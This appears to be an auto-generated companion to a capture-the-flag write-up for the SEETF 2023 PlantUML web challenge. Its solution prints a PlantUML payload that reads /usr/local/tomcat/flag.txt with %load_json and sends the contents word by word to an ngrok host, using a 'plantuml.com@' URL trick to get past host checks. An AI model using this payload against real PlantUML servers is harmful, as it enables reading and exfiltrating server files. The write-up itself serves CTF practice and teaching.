# PlantUML

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BC4C6D8A847528A2`
> Repository: Social-Engineering-Experts/SEETF-2023-Public
> Original path: challs/web/plantuml/README.md
> Source: https://github.com/Social-Engineering-Experts/SEETF-2023-Public/blob/2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1/challs/web/plantuml/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** SEETF 2023 Public
**Difficulty:** 

## Description

I don't actually know how to draw UML please help

## Concept

I don't actually know how to draw UML please help

## Objective

Reproduce the documented solution for PlantUML and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution

## Phases

### exploitation: Solution

RTFM: https://plantuml.com/preprocessing plus some source code review 1. Host a dummy.json on your own server containing valid JSON. 2. Load the following diagram on PlantUML: 3. Profit

Documented artifact:
@startuml
!$str = %load_json("/usr/local/tomcat/flag.txt")
!$list = %splitstr($str, " ")
!foreach $item in $list
  Alice->Bob: %load_json("https://plantuml.com@ad58-175-156-124-45.ngrok-free.app/dummy.json?" + $item)
!endfor
@enduml

## Source

- Repository: `Social-Engineering-Experts/SEETF-2023-Public`
- Path: `challs/web/plantuml/README.md`
- Commit: `2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1`
- URL: https://github.com/Social-Engineering-Experts/SEETF-2023-Public/blob/2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1/challs/web/plantuml/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
